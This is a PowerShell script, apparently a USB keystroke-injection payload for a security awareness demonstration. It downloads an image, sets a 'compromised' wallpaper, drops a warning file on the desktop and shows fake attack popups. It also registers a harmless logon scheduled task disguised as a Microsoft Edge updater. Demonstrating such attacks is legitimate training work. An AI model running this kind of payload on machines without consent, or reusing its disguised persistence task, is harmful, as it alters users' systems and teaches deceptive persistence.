# Download Curveball image
Add-Type -AssemblyName System.Drawing
$imgPath = "$env:TEMP\haxor.jpeg"
iwr 'https://raw.githubusercontent.com/thehairyoldgamer/CB-Ducky/refs/heads/main/haxor.jpeg' -OutFile $imgPath

# Generate split screen wallpaper
$bmp = New-Object System.Drawing.Bitmap(1920, 1080)
$g = [System.Drawing.Graphics]::FromImage($bmp)

# Left half - Curveball image
$src = [System.Drawing.Image]::FromFile($imgPath)
$g.DrawImage($src, 0, 0, 960, 1080)
$src.Dispose()

# Right half - black with red text
$g.FillRectangle([System.Drawing.Brushes]::Black, 960, 0, 960, 1080)
$red = New-Object System.Drawing.SolidBrush([System.Drawing.Color]::Red)
$white = New-Object System.Drawing.SolidBrush([System.Drawing.Color]::White)
$fntLarge = New-Object System.Drawing.Font("Courier New", 36, [System.Drawing.FontStyle]::Bold)
$fntSmall = New-Object System.Drawing.Font("Courier New", 18, [System.Drawing.FontStyle]::Regular)

$g.DrawString("THIS MACHINE HAS", $fntLarge, $red, 970, 300)
$g.DrawString("BEEN COMPROMISED", $fntLarge, $red, 970, 360)

$g.DrawString("[+] Passwords stolen", $fntSmall, $white, 970, 480)
$g.DrawString("[+] Backdoor installed", $fntSmall, $white, 970, 520)
$g.DrawString("[+] Data exfiltrated", $fntSmall, $white, 970, 560)
$g.DrawString("[+] Ransomware ready", $fntSmall, $white, 970, 600)

$g.DrawString("Curveball Solutions UK Ltd", $fntSmall, $red, 970, 720)
$g.DrawString("www.curveballsolutions.com", $fntSmall, $white, 970, 760)

$img = "$env:TEMP\compromised.bmp"
$bmp.Save($img)
$g.Dispose(); $bmp.Dispose()

# Set wallpaper
Add-Type @"
using System.Runtime.InteropServices;
public class WP {
    [DllImport("user32.dll",CharSet=CharSet.Auto)]
    public static extern bool SystemParametersInfo(int a,int b,string c,int d);
    [DllImport("user32.dll")]
    public static extern bool InvalidateRect(IntPtr hWnd, IntPtr lpRect, bool bErase);
    [DllImport("user32.dll")]
    public static extern IntPtr GetDesktopWindow();
}
"@
[WP]::SystemParametersInfo(20, 0, $img, 3)
[WP]::InvalidateRect([WP]::GetDesktopWindow(), [IntPtr]::Zero, $true)

# Add persistence
schtasks /create /tn "MicrosoftEdgeUpdateTask" /tr "powershell -w h -NonI -c exit" /sc onlogon /f 2>$null

# Drop file on desktop
$desktop = [Environment]::GetFolderPath('Desktop')
$msg = "*** THIS MACHINE HAS BEEN COMPROMISED ***`n`n" +
       "A USB device was connected to this machine.`n`n" +
       "In a real attack the following would have occurred:`n`n" +
       "  - All saved browser passwords stolen`n" +
       "  - All WiFi credentials stolen`n" +
       "  - Ransomware deployed across the network`n" +
       "  - Backdoor installed for persistent remote access`n" +
       "  - All files accessible to the attacker`n`n" +
       "This was a controlled security demonstration.`n" +
       "Curveball Solutions UK Ltd`n" +
       "www.curveballsolutions.com"
$msg | Out-File "$desktop\YOU_HAVE_BEEN_PWNED.txt" -Encoding UTF8

# Chaos popups
Add-Type -AssemblyName System.Windows.Forms

$popups = @(
    "Scanning system for credentials...",
    "Found 47 saved browser passwords",
    "Found 3 saved WiFi networks",
    "Keylogger installed successfully",
    "Establishing remote connection...",
    "Connection established - attacker has full access",
    "Exfiltrating files... 2.3GB transferred",
    "Ransomware payload ready to deploy"
)

$screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$script:openCount = $popups.Count

foreach ($msg in $popups) {
    $form = New-Object System.Windows.Forms.Form
    $form.Text = "ATTACK IN PROGRESS"
    $form.Size = New-Object System.Drawing.Size(400, 150)
    $form.StartPosition = "Manual"
    $form.TopMost = $true
    $form.FormBorderStyle = "FixedDialog"
    $form.MaximizeBox = $false
    $form.MinimizeBox = $false

    $x = Get-Random -Minimum 0 -Maximum ($screen.Width - 400)
    $y = Get-Random -Minimum 0 -Maximum ($screen.Height - 150)
    $form.Location = New-Object System.Drawing.Point($x, $y)

    $label = New-Object System.Windows.Forms.Label
    $label.Text = $msg
    $label.AutoSize = $false
    $label.Size = New-Object System.Drawing.Size(360, 50)
    $label.Location = New-Object System.Drawing.Point(10, 10)
    $label.Font = New-Object System.Drawing.Font("Arial", 10)

    $btn = New-Object System.Windows.Forms.Button
    $btn.Text = "OK"
    $btn.Location = New-Object System.Drawing.Point(160, 70)
    $btn.Add_Click({
        $script:openCount--
        $this.FindForm().Close()
        if ($script:openCount -le 0) {
            [System.Windows.Forms.Application]::ExitThread()
        }
    })

    $form.Controls.Add($label)
    $form.Controls.Add($btn)
    $form.Show()
}

[System.Windows.Forms.Application]::Run()

# Final popup
[System.Windows.Forms.MessageBox]::Show(
    "THIS MACHINE HAS BEEN COMPROMISED`n`nA USB device plugged in less than 60 seconds ago has:`n`n  [+] Modified system settings`n  [+] Installed a backdoor`n  [+] Could have stolen all your data`n  [+] Could have deployed ransomware`n`nThis was a security demonstration by`nCurveball Solutions UK Ltd`nwww.curveballsolutions.com",
    "SECURITY ALERT - YOU HAVE BEEN COMPROMISED",
    [System.Windows.Forms.MessageBoxButtons]::OK,
    [System.Windows.Forms.MessageBoxIcon]::Error
)
